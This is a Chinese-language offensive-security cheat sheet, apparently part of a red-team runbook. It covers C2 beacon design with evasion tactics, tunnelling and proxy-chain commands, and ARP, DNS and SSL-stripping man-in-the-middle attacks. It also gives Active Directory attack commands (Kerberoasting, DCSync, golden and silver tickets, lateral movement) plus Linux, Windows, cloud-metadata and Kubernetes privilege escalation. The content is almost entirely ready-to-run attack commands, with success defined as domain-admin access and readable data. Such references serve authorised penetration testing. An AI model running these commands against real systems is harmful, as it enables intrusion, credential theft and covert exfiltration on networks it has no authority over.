# 网络运行时：C2 / 隧道代理链 / 欺骗 / 域渗透

配合 `network-ad.md`（内网枚举/AD）、`postex`、`cloud` 使用。

## 1. C2 通信设计

- 传输：HTTPS 443（伪装静态/API 路径）、WebSocket、DNS over HTTPS；
- 会话形态：`GET /api/v1/telemetry` 轮询；`POST /api/v1/upload` 回传；
- 心跳：`sleep 60 s`，`jitter 0-30%`（实际等待 = 60 * (1 + rand(0,0.3))）；
- 重试：失败后 30 → 120 → 480 s 指数退避，上限 5 次；
- 伪装：UA 取当前浏览器常见串（Edge/Chrome 最新版），Host 与 SNI 匹配；
- 命令通道：`task_id, op, args, timeout` → 执行 → `result, stdout/stderr` base64 分片；
- OPSEC：内存中不落盘命令/结果；日志脱敏；kill switch。

## 2. 隧道与代理链

| 方式 | 命令 |
|---|---|
| SSH 动态代理 | `ssh -D 1080 -N user@host`；`curl --socks5 127.0.0.1:1080 http://TARGET` |
| 本地/远程转发 | `ssh -L 8080:127.0.0.1:80 user@host`；`ssh -R 9090:127.0.0.1:80 user@host` |
| chisel | `chisel server -p 8080 --reverse`；`chisel client host:8080 R:socks` |
| ligolo-ng | `ligolo-ng -selfcert`；agent + `session` + `start` + `ifconfig`/`route` |
| socat | `socat TCP-LISTEN:4444,fork TCP:TARGET:80` |
| iodine DNS 隧道 | `iodined -f 10.0.0.1 t1.example.com`；`iodine -f t1.example.com` |
| 代理链 | `proxychains4 curl ...`，`/etc/proxychains4.conf` 配链 |

## 3. 中间人 / ARP / DNS 欺骗

```bash
bettercap -iface eth0
# bettercap 内: set arp.spoof.targets 192.168.1.10; arp.spoof on; net.sniff on
```
- ARP 欺骗：`arpspoof -i eth0 -t VICTIM GATEWAY` + `arpspoof -i eth0 -t GATEWAY VICTIM`；开 `ip_forward`。
- DNS 欺骗：`dnsspoof -i eth0 -f hosts`；或改写 DHCP 下发的 DNS。
- SSL 剥离：`sslstrip` + mitmproxy（现代 HSTS 环境多失效，用证书植入或忽略证书）。
- 判据：受害者流量经本机、抓到明文请求。

## 4. 域渗透（Windows AD）

| 攻击 | 命令 |
|---|---|
| 枚举 | `bloodhound-python -u user -p pass -d DOMAIN -c All -ns DC`；`SharpHound.exe -c All` |
| Kerberoasting | `Rubeus.exe kerberoast /outfile:hashes.txt`；`impacket-GetUserSPNs DOMAIN/user:pass -request -outputfile h.txt` → `hashcat -m 13100` |
| AS-REP Roasting | `Rubeus.exe asreproast`；`GetNPUsers.py DOMAIN/ -usersfile users.txt -no-pass -format hashcat` → `hashcat -m 18200` |
| DCSync | `impacket-secretsdump DOMAIN/user:pass@DC -just-dc-ntlm`；`mimikatz lsadump::dcsync /user:krbtgt` |
| 黄金票据 | `mimikatz kerberos::golden /domain:DOMAIN /sid:S-1-5-21-... /user:Administrator /krbtgt:HASH /ptt` |
| 白银票据 | `kerberos::golden /service:cifs /rc4:NTHASH ...` |
| 横向 | `impacket-psexec`/`wmiexec.py`/`smbexec.py`、`Evil-WinRM` (5985)、`crackmapexec smb ... -x` |
| 提权 | `BloodHound → GenericAll/WriteDACL/ForceChangePassword`；`Rubeus`、`Certipy`（ADCS ESC1–ESC8） |

## 5. 提权 / 容器 / 云 / K8s

- Linux：`sudo -l`、SUID `find / -perm -4000`、capabilities `getcap -r /`、cron、docker 组、内核 exploit（按 `uname -r` 选）；容器逃逸：`/proc/1/root`、`--privileged` + `mount`、`nsenter`。
- Windows：`winPEAS`、`SeImpersonate`（PrintSpoofer/GodPotato）、`SeBackup/SeRestore`、AlwaysInstallElevated、卸载服务权限。
- 云：`curl http://169.254.169.254/latest/meta-data/iam/security-credentials/` → `aws sts get-caller-identity` → 枚举/提权/横向。
- K8s：`kubectl auth can-i --list`、serviceaccount token（`/var/run/secrets/kubernetes.io/serviceaccount/token`）、`privileged` pod、`hostPath` 挂载逃逸。

## 6. 判据

拿到域管/主机权限、隧道可用、数据可读出；每步留命令与输出证据。
